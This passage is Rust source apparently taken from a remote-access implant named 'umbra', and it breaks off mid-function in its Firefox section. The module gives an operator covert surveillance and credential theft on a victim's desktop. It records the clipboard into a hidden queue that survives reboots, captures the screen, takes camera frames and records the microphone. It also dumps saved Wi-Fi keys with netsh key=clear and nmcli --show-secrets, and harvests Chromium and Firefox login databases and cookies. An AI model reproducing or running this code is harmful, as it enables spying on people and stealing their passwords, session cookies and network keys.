//! The senses of the desktop.
//!
//! A workstation has more to give than a shell: it has a window table, a
//! clipboard, a screen that moves, a wireless radio, browsers that keep
//! the passwords of the user, security software that watches the machine
//! and USB keys that carry the identity of the person.  These are the
//! tasks that answer for them.
//!
//! The tools of the platform are the shortest path to most of it: the
//! wireless keys, the security software, the USB keys and the browser
//! profiles live in places that a tool of the system knows and the
//! implant does not.  Where the platform has an API that says more than
//! its tools do -- the window table of Windows -- the API is used
//! directly, through the FFI, so the implant takes no dependency for it.
//!
//! Every platform answers with its own tools, and every family says what
//! it could not read.  A wireless key that belongs to another user of the
//! machine is not readable, a browser that is locked is not readable, and
//! the report says so instead of pretending that the machine has nothing
//! to give.

use crate::creds::Credential;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Mutex;
use std::time::Duration;

/// The file the queue of the watchers lives in.
const WATCH_FILE: &str = "watch.state";

/// How many items the queue of the watchers keeps.
const MAX_QUEUE: usize = 400;

/// The longest run of printable bytes the scanners accept.
const MIN_STRING: usize = 6;

// ---------------------------------------------------------------------------
// The shell of the platform
// ---------------------------------------------------------------------------

/// Run a command of the platform and return what it printed.
///
/// The tools of the system know the places the implant cannot reach: the
/// wireless profiles, the security software, the USB keys and the
/// browser profiles.  A tool that is not installed answers with an
/// error, and the caller says which tool was missing instead of
/// pretending that the machine has nothing to give.
fn run(cmd: &str, timeout_secs: u64) -> Option<String> {
    let outcome = crate::task::shell(cmd, timeout_secs);
    if outcome.out.is_empty() {
        return None;
    }
    Some(String::from_utf8_lossy(&outcome.out).to_string())
}

/// Run a command and return its bytes.
///
/// The capture of the screen is binary, so the error stream is thrown
/// away before the command runs: a warning of the tool in the middle of
/// a picture would corrupt it.
fn run_bytes(cmd: &str, timeout_secs: u64) -> Option<Vec<u8>> {
    let outcome = crate::task::shell(cmd, timeout_secs);
    if outcome.out.is_empty() {
        return None;
    }
    Some(outcome.out)
}

// ---------------------------------------------------------------------------
// The window table
// ---------------------------------------------------------------------------

/// The windows of the desktop.
///
/// One line per window: the process, the class, the title and whether it
/// is on the screen.  The title of a window is the name of the document
/// the user is working on, and the name of the process is the name of the
/// program.
#[cfg(windows)]
pub fn window_list() -> Result<String, String> {
    let mut rows: Vec<String> = Vec::new();
    unsafe {
        let param = &mut rows as *mut Vec<String> as *mut std::os::raw::c_void;
        win32::EnumWindows(collect_window, param);
    }
    if rows.is_empty() {
        return Err("the window table is empty: the session has no window".to_string());
    }
    let mut out = String::new();
    out.push_str(&format!("window.list: {} windows\n", rows.len()));
    for row in &rows {
        out.push_str("  ");
        out.push_str(row);
        out.push('\n');
    }
    Ok(out)
}

/// The window table of macOS.
///
/// The system has no command that lists the windows, so the list comes
/// from the accessibility of the system, which needs the permission of
/// the user: the report says what it got and what it did not.
#[cfg(target_os = "macos")]
pub fn window_list() -> Result<String, String> {
    let mut out = String::new();
    let front = run(
        "osascript -e 'tell application \"System Events\" to get name of first application process whose frontmost is true' 2>/dev/null",
        20,
    );
    match front {
        Some(text) => {
            out.push_str(&format!(
                "window.list: the frontmost application is {}\n",
                text.trim()
            ));
        }
        None => {
            out.push_str(
                "window.list: the accessibility of the system refused the question; the list of the windows needs the permission of the user\n",
            );
        }
    }
    let visible = run(
        "osascript -e 'tell application \"System Events\" to get name of every application process whose visible is true' 2>/dev/null",
        25,
    );
    match visible {
        Some(text) => {
            let names: Vec<&str> = text
                .trim()
                .split(',')
                .map(|item| item.trim())
                .filter(|item| !item.is_empty())
                .collect();
            out.push_str(&format!(
                "window.list: {} visible applications\n",
                names.len()
            ));
            for name in names {
                out.push_str(&format!("  {}\n", name));
            }
        }
        None => out.push_str("window.list: the list of the applications is not readable\n"),
    }
    Ok(out)
}

/// The window table of Linux.
///
/// The tools of the desktop are the way in: `wmctrl` knows the list, and
/// `xdotool` is the fallback.  A headless machine has neither, and the
/// report says so.
#[cfg(not(any(windows, target_os = "macos")))]
pub fn window_list() -> Result<String, String> {
    if let Some(text) = run("wmctrl -lp 2>/dev/null", 20) {
        if !text.trim().is_empty() {
            let rows: Vec<&str> = text
                .lines()
                .filter(|line| !line.trim().is_empty())
                .collect();
            let mut out = String::new();
            out.push_str(&format!("window.list: {} windows (wmctrl)\n", rows.len()));
            for row in rows {
                out.push_str("  ");
                out.push_str(row.trim());
                out.push('\n');
            }
            return Ok(out);
        }
    }
    if let Some(text) = run(
        "for id in $(xdotool search --onlyvisible --name '.' 2>/dev/null); do echo \"$id|$(xdotool getwindowname $id 2>/dev/null)\"; done",
        25,
    ) {
        let rows: Vec<&str> = text.lines().filter(|line| !line.trim().is_empty()).collect();
        if !rows.is_empty() {
            let mut out = String::new();
            out.push_str(&format!("window.list: {} windows (xdotool)\n", rows.len()));
            for row in rows {
                out.push_str("  ");
                out.push_str(row.trim());
                out.push('\n');
            }
            return Ok(out);
        }
    }
    Err(
        "the window table is not readable: the machine has neither wmctrl nor xdotool, and a headless session has no windows"
            .to_string(),
    )
}

/// The API of the window table of Windows.
#[cfg(windows)]
mod win32 {
    use std::os::raw::{c_int, c_void};

    pub type HWND = *mut c_void;
    pub type BOOL = i32;
    pub type DWORD = u32;
    pub type WCHAR = u16;

    #[repr(C)]
    pub struct RECT {
        pub left: c_int,
        pub top: c_int,
        pub right: c_int,
        pub bottom: c_int,
    }

    pub type EnumWindowsProc = extern "system" fn(HWND, *mut c_void) -> BOOL;

    #[link(name = "user32")]
    extern "system" {
        pub fn EnumWindows(callback: EnumWindowsProc, param: *mut c_void) -> BOOL;
        pub fn GetWindowTextW(hwnd: HWND, text: *mut WCHAR, max: c_int) -> c_int;
        pub fn GetClassNameW(hwnd: HWND, text: *mut WCHAR, max: c_int) -> c_int;
        pub fn GetWindowThreadProcessId(hwnd: HWND, pid: *mut DWORD) -> DWORD;
        pub fn IsWindowVisible(hwnd: HWND) -> BOOL;
        pub fn GetWindowRect(hwnd: HWND, rect: *mut RECT) -> BOOL;
    }
}

/// The callback of the window table.
///
/// The list is walked with `EnumWindows`, which every window of the
/// session carries: the visible ones and the hidden ones, because the
/// hidden ones are the interesting ones.
#[cfg(windows)]
extern "system" fn collect_window(
    hwnd: win32::HWND,
    param: *mut std::os::raw::c_void,
) -> win32::BOOL {
    let rows = unsafe { &mut *(param as *mut Vec<String>) };
    let mut text = [0u16; 512];
    let length = unsafe { win32::GetWindowTextW(hwnd, text.as_mut_ptr(), 512) };
    if length <= 0 {
        return 1;
    }
    let title = String::from_utf16_lossy(&text[..length as usize]);
    let mut class = [0u16; 256];
    let class_length = unsafe { win32::GetClassNameW(hwnd, class.as_mut_ptr(), 256) };
    let class_name = String::from_utf16_lossy(&class[..class_length.max(0) as usize]);
    let mut pid: win32::DWORD = 0;
    unsafe { win32::GetWindowThreadProcessId(hwnd, &mut pid) };
    let visible = unsafe { win32::IsWindowVisible(hwnd) } != 0;
    let mut rect = win32::RECT {
        left: 0,
        top: 0,
        right: 0,
        bottom: 0,
    };
    let placed = unsafe { win32::GetWindowRect(hwnd, &mut rect) } != 0;
    let size = if placed {
        format!("{}x{}", rect.right - rect.left, rect.bottom - rect.top)
    } else {
        String::from("-")
    };
    rows.push(format!(
        "{}|{}|{}|{}|{}",
        pid,
        if visible { "shown" } else { "hidden" },
        class_name,
        size,
        title
    ));
    1
}

// ---------------------------------------------------------------------------
// The clipboard of the desktop
// ---------------------------------------------------------------------------

/// The watcher of the clipboard.
///
/// The same model as the phone: the watcher is started, it keeps what
/// was copied in a queue that survives a reboot, and the operator polls
/// the queue.
pub fn clipboard_watch(action: &str, interval_ms: u64) -> Result<String, String> {
    match action {
        "start" => {
            start_watcher(interval_ms);
            Ok("clipboard.watch: the watcher of the clipboard is running\n".to_string())
        }
        "stop" => {
            stop_watcher();
            Ok("clipboard.watch: the watcher of the clipboard was stopped\n".to_string())
        }
        "poll" => {
            let items = drain_queue();
            if items.is_empty() {
                return Ok("clipboard.watch: the queue is empty\n".to_string());
            }
            let mut out = String::new();
            out.push_str(&format!("clipboard.watch: {} items\n", items.len()));
            for item in &items {
                out.push_str(item);
                out.push('\n');
            }
            Ok(out)
        }
        _ => {
            let mut out = String::new();
            out.push_str(&format!(
                "clipboard.watch: the watcher is {}\n",
                if watcher_running() {
                    "running"
                } else {
                    "stopped"
                }
            ));
            out.push_str(&format!(
                "clipboard.watch: the queue holds {} items\n",
                queue_len()
            ));
            Ok(out)
        }
    }
}

/// Whether the watcher runs.
fn watcher_running() -> bool {
    WATCHER.load(Ordering::SeqCst)
}

/// The flag of the watcher.
static WATCHER: AtomicBool = AtomicBool::new(false);

/// The last thing the watcher saw, so a copy that does not change is not
/// queued twice.
static LAST_SEEN: Mutex<Option<String>> = Mutex::new(None);

/// Start the watcher of the clipboard.
fn start_watcher(interval_ms: u64) {
    if watcher_running() {
        return;
    }
    WATCHER.store(true, Ordering::SeqCst);
    let wait = Duration::from_millis(interval_ms.clamp(250, 60_000));
    std::thread::spawn(move || {
        while watcher_running() {
            if let Ok(text) = read_clipboard() {
                let mut last = match LAST_SEEN.lock() {
                    Ok(guard) => guard,
                    Err(poisoned) => poisoned.into_inner(),
                };
                if last.as_deref() != Some(text.as_str()) {
                    *last = Some(text.clone());
                    drop(last);
                    queue_push("clipboard", &text);
                }
            }
            std::thread::sleep(wait);
        }
    });
}

/// Stop the watcher of the clipboard.
///
/// The end of the engagement calls it: a watcher that runs writes into
/// the state that is about to go.
pub fn stop_watcher() {
    WATCHER.store(false, Ordering::SeqCst);
}

/// Read the clipboard of the machine.
///
/// Windows and macOS have their own way; on Linux the clipboard belongs
/// to the desktop session, so the tools of the session read it.
#[cfg(any(windows, target_os = "macos"))]
fn read_clipboard() -> Result<String, String> {
    crate::desktop::clipboard()
}

/// Read the clipboard of the session of Linux.
#[cfg(not(any(windows, target_os = "macos")))]
fn read_clipboard() -> Result<String, String> {
    for cmd in [
        "xclip -o -selection clipboard 2>/dev/null",
        "wl-paste --no-newline 2>/dev/null",
        "xsel --clipboard --output 2>/dev/null",
    ] {
        if let Some(text) = run(cmd, 10) {
            if !text.trim().is_empty() {
                return Ok(text);
            }
        }
    }
    Err("the clipboard of the session is not readable: no tool of the session answered".to_string())
}

// ---------------------------------------------------------------------------
// The queue of the watchers
// ---------------------------------------------------------------------------

/// Where the queue of the watchers lives.
///
/// It sits next to the state of the persistence, so it follows the user
/// the implant runs as and survives a reboot.
fn watch_path() -> PathBuf {
    home().join(".umbra").join(WATCH_FILE)
}

/// Put an item into the queue.
fn queue_push(kind: &str, text: &str) {
    let path = watch_path();
    let mut items = read_queue(&path);
    items.push(format!("{}|{}|{}", kind, now_millis(), escape(text)));
    while items.len() > MAX_QUEUE {
        items.remove(0);
    }
    write_queue(&path, &items);
}

/// The items of the queue.
fn queue_len() -> usize {
    read_queue(&watch_path()).len()
}

/// Take the items of the queue.
fn drain_queue() -> Vec<String> {
    let path = watch_path();
    let items = read_queue(&path);
    write_queue(&path, &[]);
    items.iter().map(|item| queue_line(item)).collect()
}

/// Read the queue from the disk.
///
/// The items are kept as they are written: `kind|time|text`, and the text
/// is escaped.  The escape and the unescape are the two halves of one
/// round trip, and the queue has to survive it -- a queue that is read,
/// written and read again must hold the same items.
fn read_queue(path: &PathBuf) -> Vec<String> {
    match std::fs::read_to_string(path) {
        Ok(raw) => raw
            .lines()
            .filter(|line| !line.trim().is_empty())
            .map(|line| line.to_string())
            .collect(),
        Err(_) => Vec::new(),
    }
}

/// Write the queue to the disk.
fn write_queue(path: &PathBuf, items: &[String]) {
    if let Some(parent) = path.parent() {
        let _ = std::fs::create_dir_all(parent);
    }
    let _ = std::fs::write(path, items.join("\n"));
}

/// One item of the queue, as a line of the report.
fn queue_line(item: &str) -> String {
    let mut parts = item.splitn(3, '|');
    let kind = parts.next().unwrap_or("");
    let at = parts.next().unwrap_or("");
    let text = parts.next().unwrap_or("");
    format!("{} {} {}", kind, at, unescape(text))
}

/// Escape the separator of the queue.
fn escape(text: &str) -> String {
    text.replace('\\', "\\\\")
        .replace('\n', "\\n")
        .replace('\r', "\\r")
        .replace('|', "\\p")
}

/// Unescape the separator of the queue.
fn unescape(text: &str) -> String {
    let mut out = String::new();
    let mut chars = text.chars();
    while let Some(char) = chars.next() {
        if char == '\\' {
            match chars.next() {
                Some('n') => out.push('\n'),
                Some('r') => out.push('\r'),
                Some('p') => out.push('|'),
                Some('\\') => out.push('\\'),
                Some(other) => {
                    out.push('\\');
                    out.push(other);
                }
                None => out.push('\\'),
            }
            continue;
        }
        out.push(char);
    }
    out
}

/// The time in milliseconds, for the queue.
fn now_millis() -> u128 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis())
        .unwrap_or(0)
}

// ---------------------------------------------------------------------------
// The screen in motion
// ---------------------------------------------------------------------------

/// The screen of the machine, a picture at a time.
///
/// The frames travel as partial results, so a stream of the screen fits
/// through the frames of the protocol.
pub fn screen_stream(frames: usize, fps: u32) -> Result<Vec<Vec<u8>>, String> {
    let count = frames.clamp(1, 30);
    let wait = Duration::from_millis(1000 / u64::from(fps.clamp(1, 30).max(1)));
    let mut out = Vec::new();
    for index in 0..count {
        if index > 0 {
            std::thread::sleep(wait);
        }
        out.push(capture_screen()?);
    }
    Ok(out)
}

/// One picture of the screen of Windows and macOS.
#[cfg(any(windows, target_os = "macos"))]
fn capture_screen() -> Result<Vec<u8>, String> {
    crate::desktop::screen()
}

/// One picture of the screen of Linux.
#[cfg(not(any(windows, target_os = "macos")))]
fn capture_screen() -> Result<Vec<u8>, String> {
    for cmd in [
        "import -window root png:- 2>/dev/null",
        "scrot -z - 2>/dev/null",
        "maim -f png - 2>/dev/null",
    ] {
        if let Some(data) = run_bytes(cmd, 25) {
            if data.len() > 128 {
                return Ok(data);
            }
        }
    }
    Err(
        "the screen of the machine is not readable: none of import, scrot or maim is installed"
            .to_string(),
    )
}

// ---------------------------------------------------------------------------
// The camera and the microphone
// ---------------------------------------------------------------------------
//
// Neither device has a driver in the implant: a frame of the camera
// or a few seconds of the microphone is the work of the capture tools
// of the system (ffmpeg and its platform friends), the same way the
// screen of Linux is the work of xwd.  A machine without the tools
// answers with the list of what was tried, never with invented media.

/// The most media one capture may carry.
const MAX_MEDIA_BYTES: usize = 32 * 1024 * 1024;

/// One frame of the camera, as JPEG bytes.
///
/// `device` names the capture device when the operator knows it
/// (`/dev/video1` on Linux, an avfoundation index on macOS, a DirectShow
/// name on Windows); without one the platform default is asked for.
pub fn camera_frame(device: Option<&str>) -> Result<Vec<u8>, String> {
    let mut tried: Vec<String> = Vec::new();
    let (format, input) = camera_input(device);
    let ffmpeg: [&str; 16] = [
        "ffmpeg",
        "-hide_banner",
        "-loglevel",
        "error",
        "-y",
        "-f",
        format.as_str(),
        "-i",
        input.as_str(),
        "-frames:v",
        "1",
        "-f",
        "image2pipe",
        "-vcodec",
        "mjpeg",
        "-",
    ];
    tried.push("ffmpeg".to_string());
    if let Some(data) = run_tool(ffmpeg[0], &ffmpeg[1..], 30) {
        if data.len() > 128 {
            return media_checked(data);
        }
    }
    #[cfg(target_os = "linux")]
    tried.push("fswebcam".to_string());
    if let Some(data) = camera_fswebcam(&input) {
        if data.len() > 128 {
            return media_checked(data);
        }
    }
    Err(format!(
        "the camera could not be read: none of {} answered (no capture device, or no capture tool installed)",
        tried.join(", ")
    ))
}

/// A few seconds of the microphone, as WAV bytes.
///
/// The length is the operator's (`seconds`, clamped to two minutes);
/// the device is the platform default unless `device` names one.
pub fn microphone(seconds: u64, device: Option<&str>) -> Result<Vec<u8>, String> {
    let secs = seconds.clamp(1, 120);
    let secs_text = secs.to_string();
    let mut tried: Vec<String> = Vec::new();
    let (format, input) = microphone_input(device);
    let ffmpeg: [&str; 14] = [
        "ffmpeg",
        "-hide_banner",
        "-loglevel",
        "error",
        "-y",
        "-f",
        format.as_str(),
        "-i",
        input.as_str(),
        "-t",
        secs_text.as_str(),
        "-f",
        "wav",
        "-",
    ];
    tried.push("ffmpeg".to_string());
    if let Some(data) = run_tool(ffmpeg[0], &ffmpeg[1..], secs + 15) {
        if data.len() > 128 {
            return media_checked(data);
        }
    }
    #[cfg(target_os = "linux")]
    tried.push("arecord".to_string());
    if let Some(data) = microphone_arecord(secs) {
        if data.len() > 128 {
            return media_checked(data);
        }
    }
    Err(format!(
        "the microphone could not be read: none of {} answered (no capture device, or no capture tool installed)",
        tried.join(", ")
    ))
}

/// The fswebcam frame, on Linux: the tool writes a file, so the
/// capture is read back from the temp file it wrote (the tools
/// above speak stdout, a file is the shape this one speaks).
#[cfg(target_os = "linux")]
fn camera_fswebcam(input: &str) -> Option<Vec<u8>> {
    let path = std::env::temp_dir().join(format!("umbra-camera-{}.jpg", std::process::id()));
    let target = path.to_string_lossy().to_string();
    let args = ["-r", "640x480", "--no-banner", "-d", input, target.as_str()];
    let _ = run_tool("fswebcam", &args, 30);
    let data = std::fs::read(&path).ok();
    let _ = std::fs::remove_file(&path);
    data
}

/// No fswebcam off Linux.
#[cfg(not(target_os = "linux"))]
fn camera_fswebcam(_input: &str) -> Option<Vec<u8>> {
    None
}

/// The arecord capture, on Linux: with no file named it writes the
/// WAV to its stdout.
#[cfg(target_os = "linux")]
fn microphone_arecord(secs: u64) -> Option<Vec<u8>> {
    run_tool("arecord", &["-d", &secs.to_string()], secs + 15)
}

/// No arecord off Linux.
#[cfg(not(target_os = "linux"))]
fn microphone_arecord(_secs: u64) -> Option<Vec<u8>> {
    None
}

/// The capture format and input of the camera, ffmpeg-shaped.
#[cfg(target_os = "macos")]
fn camera_input(device: Option<&str>) -> (String, String) {
    (
        "avfoundation".to_string(),
        device.unwrap_or("0").to_string(),
    )
}

/// The capture format and input of the camera, ffmpeg-shaped.
#[cfg(windows)]
fn camera_input(device: Option<&str>) -> (String, String) {
    (
        "dshow".to_string(),
        format!("video={}", device.unwrap_or("Integrated Camera")),
    )
}

/// The capture format and input of the camera, ffmpeg-shaped.
#[cfg(not(any(windows, target_os = "macos")))]
fn camera_input(device: Option<&str>) -> (String, String) {
    (
        "video4linux2".to_string(),
        device.unwrap_or("/dev/video0").to_string(),
    )
}

/// The capture format and input of the microphone, ffmpeg-shaped.
#[cfg(target_os = "macos")]
fn microphone_input(device: Option<&str>) -> (String, String) {
    (
        "avfoundation".to_string(),
        format!(":{}", device.unwrap_or("0")),
    )
}

/// The capture format and input of the microphone, ffmpeg-shaped.
#[cfg(windows)]
fn microphone_input(device: Option<&str>) -> (String, String) {
    (
        "dshow".to_string(),
        format!("audio={}", device.unwrap_or("Microphone")),
    )
}

/// The capture format and input of the microphone, ffmpeg-shaped.
#[cfg(not(any(windows, target_os = "macos")))]
fn microphone_input(device: Option<&str>) -> (String, String) {
    ("alsa".to_string(), device.unwrap_or("default").to_string())
}

/// The size law of the media captures: a frame, or a few seconds of
/// sound, fits; a runaway tool does not get to fill the result.
fn media_checked(data: Vec<u8>) -> Result<Vec<u8>, String> {
    if data.len() > MAX_MEDIA_BYTES {
        return Err(format!(
            "the capture is {} bytes, over the {} the implant will carry",
            data.len(),
            MAX_MEDIA_BYTES
        ));
    }
    Ok(data)
}

/// Run one capture tool with an output pipe and a deadline.
///
/// The deadline matters: a camera that never answers must not hold
/// the cycle hostage, so the child is killed when its time is up and
/// the caller hears about the tools that were tried, not a hang.  The
/// pipe is drained by a thread of its own, so a chatty tool cannot
/// fill its pipe and stop moving while the deadline is watched.
fn run_tool(program: &str, args: &[&str], timeout_secs: u64) -> Option<Vec<u8>> {
    use std::io::Read;
    use std::process::{Command, Stdio};
    use std::sync::mpsc;
    let mut child = Command::new(program)
        .args(args)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .ok()?;
    let mut pipe = child.stdout.take()?;
    let (sender, receiver) = mpsc::channel::<Vec<u8>>();
    std::thread::spawn(move || {
        let mut buf = Vec::new();
        let mut chunk = [0u8; 8192];
        loop {
            match pipe.read(&mut chunk) {
                Ok(0) => break,
                Ok(n) => {
                    buf.extend_from_slice(&chunk[..n]);
                    if buf.len() > MAX_MEDIA_BYTES * 2 {
                        break;
                    }
                }
                Err(_) => break,
            }
        }
        let _ = sender.send(buf);
    });
    let deadline = std::time::Instant::now() + Duration::from_secs(timeout_secs.max(1));
    loop {
        match child.try_wait() {
            Ok(Some(status)) => {
                // The reader ends at EOF, which the exit causes, and
                // its buffer is the whole capture.
                let out = receiver.recv().unwrap_or_default();
                if status.success() && !out.is_empty() {
                    return Some(out);
                }
                return None;
            }
            Ok(None) => {
                if std::time::Instant::now() >= deadline {
                    let _ = child.kill();
                    let _ = child.wait();
                    return None;
                }
                std::thread::sleep(Duration::from_millis(25));
            }
            Err(_) => return None,
        }
    }
}

// ---------------------------------------------------------------------------
// The wireless networks
// ---------------------------------------------------------------------------

/// The saved networks of the machine.
///
/// The saved networks carry the keys, and the keys belong to the user
/// who typed them: the implant runs as that user, so it reads what that
/// user may read, and says so when the key is hidden.
#[cfg(windows)]
pub fn wifi_profiles() -> Result<String, String> {
    let mut out = String::new();
    out.push_str("wifi.profiles: the saved profiles (netsh)\n");
    match run("netsh wlan show profiles", 30) {
        Some(text) => {
            let names = wlan_profile_names(&text);
            out.push_str(&format!("wifi.profiles: {} saved profiles\n", names.len()));
            for name in &names {
                out.push_str(&format!("  profile: {}\n", name));
                let command = format!("netsh wlan show profile name=\"{}\" key=clear 2>nul", name);
                match run(&command, 30) {
                    Some(detail) => {
                        for line in detail.lines() {
                            let trimmed = line.trim();
                            if trimmed.starts_with("SSID")
                                || trimmed.starts_with("Authentication")
                                || trimmed.starts_with("Encryption")
                                || trimmed.contains("Key Content")
                            {
                                out.push_str(&format!("    {}\n", trimmed));
                            }
                        }
                    }
                    None => out.push_str("    the profile could not be read\n"),
                }
            }
        }
        None => out.push_str("wifi.profiles: the wireless radio did not answer (netsh)\n"),
    }
    if let Some(text) = run("netsh wlan show interfaces", 20) {
        for line in text.lines() {
            let trimmed = line.trim();
            if trimmed.starts_with("Name")
                || trimmed.starts_with("State")
                || trimmed.starts_with("SSID")
                || trimmed.starts_with("BSSID")
                || trimmed.starts_with("Channel")
                || trimmed.starts_with("Signal")
            {
                out.push_str(&format!("wifi.profiles: {}\n", trimmed));
            }
        }
    }
    Ok(out)
}

/// The preferred networks of a mac.
///
/// The keys of the networks live in the keychain of the user, and the
/// implant says where they are instead of pretending to have them.
#[cfg(target_os = "macos")]
pub fn wifi_profiles() -> Result<String, String> {
    let mut out = String::new();
    out.push_str("wifi.profiles: the preferred networks (networksetup)\n");
    match run("networksetup -listpreferredwirelessnetworks", 30) {
        Some(text) => {
            let rows: Vec<&str> = text
                .lines()
                .map(|line| line.trim())
                .filter(|line| !line.is_empty() && !line.starts_with("Preferred"))
                .collect();
            out.push_str(&format!(
                "wifi.profiles: {} preferred networks\n",
                rows.len()
            ));
            for row in rows {
                out.push_str(&format!("  {}\n", row));
            }
        }
        None => out.push_str("wifi.profiles: the wireless networks are not readable\n"),
    }
    out.push_str("wifi.profiles: the keys of the networks are in the keychain of the user\n");
    Ok(out)
}

/// The networks of a machine of Linux.
#[cfg(not(any(windows, target_os = "macos")))]
pub fn wifi_profiles() -> Result<String, String> {
    let mut out = String::new();
    out.push_str("wifi.profiles: the networks around the machine (nmcli)\n");
    match run(
        "nmcli -t -f SSID,BSSID,SIGNAL,SECURITY device wifi list 2>/dev/null",
        30,
    ) {
        Some(text) => {
            let rows: Vec<&str> = text
                .lines()
                .map(|line| line.trim())
                .filter(|line| !line.is_empty())
                .collect();
            out.push_str(&format!(
                "wifi.profiles: {} networks in the air\n",
                rows.len()
            ));
            for row in rows {
                out.push_str(&format!("  {}\n", row));
            }
        }
        None => out.push_str("wifi.profiles: the radio did not answer (nmcli)\n"),
    }
    out.push_str("wifi.profiles: the saved networks\n");
    match run(
        "nmcli --show-secrets -t -f NAME,TYPE,DEVICE connection show 2>/dev/null",
        30,
    ) {
        Some(text) => {
            let rows: Vec<&str> = text
                .lines()
                .map(|line| line.trim())
                .filter(|line| !line.is_empty())
                .collect();
            for row in rows {
                out.push_str(&format!("  {}\n", row));
            }
        }
        None => {
            out.push_str("  the saved networks are not readable without the rights of the user\n")
        }
    }
    Ok(out)
}

/// The names of the saved profiles of Windows.
///
/// The list of `netsh` prints one profile per line, and the name is
/// behind the colon.
#[cfg(windows)]
fn wlan_profile_names(text: &str) -> Vec<String> {
    let mut names = Vec::new();
    for line in text.lines() {
        let trimmed = line.trim();
        if let Some(rest) = trimmed.strip_prefix("All User Profile") {
            if let Some(name) = rest.split(':').nth(1) {
                let name = name.trim();
                if !name.is_empty() {
                    names.push(name.to_string());
                }
            }
        }
    }
    names
}

// ---------------------------------------------------------------------------
// The browsers
// ---------------------------------------------------------------------------

/// The credentials of the browsers of the machine.
///
/// The report is the shape of the credential report of the framework:
/// the accounts and the services are named, and the material itself is
/// only there when the operator asks for it.
pub fn browser_creds(
    want_passwords: bool,
    want_cookies: bool,
) -> Result<(String, Vec<Credential>), String> {
    let label = if want_cookies && !want_passwords {
        "browser.cookies"
    } else {
        "browser.creds"
    };
    let mut found: Vec<Credential> = Vec::new();
    let mut notes: Vec<String> = Vec::new();
    if want_passwords {
        for (browser, path) in browser_files() {
            if !path.exists() {
                continue;
            }
            notes.push(format!("{}: {}", browser, path.display()));
            match chrome_login_data(&path, &browser) {
                Ok(mut entries) => found.append(&mut entries),
                Err(e) => notes.push(format!("{}: {}", browser, e)),
            }
        }
        for (browser, path) in firefox_logins() {
            if !path.exists() {
                continue;
            }
            notes.push(format!("{}: {}", browser, path.display()));
            match firefox_entries(&path, &browser) {
                Ok(mut entries) => found.append(&mut entries),
                Err(e) => notes.push(format!("{}: {}", browser, e)),
            }
        }
    }
    if want_cookies {
        for (browser, path) in browser_cookie_files() {
            if !path.exists() {
                continue;
            }
            notes.push(format!("{}: {}", browser, path.display()));
            match chrome_cookies(&path, &browser) {
                Ok(mut entries) => found.append(&mut entries),
                Err(e) => notes.push(format!("{}: {}", browser, e)),
            }
        }
        for (browser, path) in firefox_cookie_files() {
            if !path.exists() {
                continue;
            }
            notes.push(format!("{}: {}", browser, path.display()));
            match firefox_cookies(&path, &browser) {
                Ok(mut entries) => found.append(&mut entries),
                Err(e) => notes.push(format!("{}: {}", browser, e)),
            }
        }
    }
    if found.is_empty() && notes.is_empty() {
        return Err(
            "no browser profile of this user was found: the implant runs as a user that does not use one"
                .to_string(),
        );
    }
    let mut out = String::new();
    out.push_str(&format!(
        "{}: {} pieces of material in {} profiles\n",
        label,
        found.len(),
        notes.len()
    ));
    for entry in &found {
        out.push_str(&format!(
            "  {} | {} | {} | confidence {} | {}\n",
            entry.kind, entry.target, entry.account, entry.confidence, entry.note
        ));
    }
    for note in &notes {
        out.push_str(&format!("{}: {}\n", label, note));
    }
    if found.is_empty() {
        out.push_str(&format!(
            "{}: the material itself is not readable: the databases of the browsers are locked to the user that wrote them\n",
            label
        ));
    }
    Ok((out, found))
}

/// The profile directories of the Chromium browsers: the name of the
/// browser and the directory of one profile (Default, Profile 1, ...)
/// under its root.  The login database lives in the directory, the
/// cookie store beside it or under `Network\`.
fn chromium_profile_dirs() -> Vec<(String, PathBuf)> {
    let mut out: Vec<(String, PathBuf)> = Vec::new();
    // The profile roots of the Chromium browsers, once per platform.
    let roots: Vec<(&str, PathBuf)> = if cfg!(target_os = "windows") {
        let local = std::env::var("LOCALAPPDATA")
            .map(PathBuf::from)
            .unwrap_or_default();
        vec![
            (
                "chrome",
                local.join("Google").join("Chrome").join("User Data"),
            ),
            (
                "edge",
                local.join("Microsoft").join("Edge").join("User Data"),
            ),
            (
                "brave",
                local
                    .join("BraveSoftware")
                    .join("Brave-Browser")
                    .join("User Data"),
            ),
            ("chromium", local.join("Chromium").join("User Data")),
        ]
    } else if cfg!(target_os = "macos") {
        let base = home().join("Library/Application Support");
        vec![
            ("chrome", base.join("Google").join("Chrome")),
            ("edge", base.join("Microsoft Edge")),
            ("brave", base.join("BraveSoftware").join("Brave-Browser")),
            ("chromium", base.join("Chromium")),
        ]
    } else {
        let base = home().join(".config");
        vec![
            ("chrome", base.join("google-chrome")),
            ("edge", base.join("microsoft-edge")),
            ("brave", base.join("BraveSoftware").join("Brave-Browser")),
            ("chromium", base.join("chromium")),
        ]
    };
    for (name, root) in roots {
        if let Ok(dirs) = std::fs::read_dir(&root) {
            let mut profiles: Vec<PathBuf> = dirs
                .flatten()
                .map(|e| e.path())
                .filter(|p| p.is_dir())
                .collect();
            profiles.sort();
            for profile in profiles {
                out.push((name.to_string(), profile));
            }
        }
    }
    out
}

/// The login databases of the Chromium browsers.
fn browser_files() -> Vec<(String, PathBuf)> {
    let mut out: Vec<(String, PathBuf)> = Vec::new();
    for (name, profile) in chromium_profile_dirs() {
        let login = profile.join("Login Data");
        if login.exists() {
            out.push((name, login));
        }
    }
    out
}

/// The cookie stores of the Chromium browsers: `Cookies` beside the
/// login database, and `Network\Cookies` in the profiles that moved it
/// there (every Chromium since the eighty-first version or so).
fn browser_cookie_files() -> Vec<(String, PathBuf)> {
    let mut out: Vec<(String, PathBuf)> = Vec::new();
    for (name, profile) in chromium_profile_dirs() {
        for candidate in [
            profile.join("Cookies"),
            profile.join("Network").join("Cookies"),
        ] {
            if candidate.exists() {
                out.push((name.clone(), candidate));
            }
        }
    }
    out
}

/// The profile directories of Firefox.
fn firefox_profiles() -> Vec<PathBuf> {
    let base = if cfg!(target_os = "windows") {
        std::env::var("APPDATA")
            .map(PathBuf::from)
            .unwrap_or_default()
    } else if cfg!(target_os = "macos") {
        home().join("Library/Application Support")
    } else {
        home().join(".mozilla")
    };
    let profiles = base.join("Firefox").join("Profiles");
    let mut out = Vec::new();
    if let Ok(dirs) = std::fs::read_dir(&profiles) {
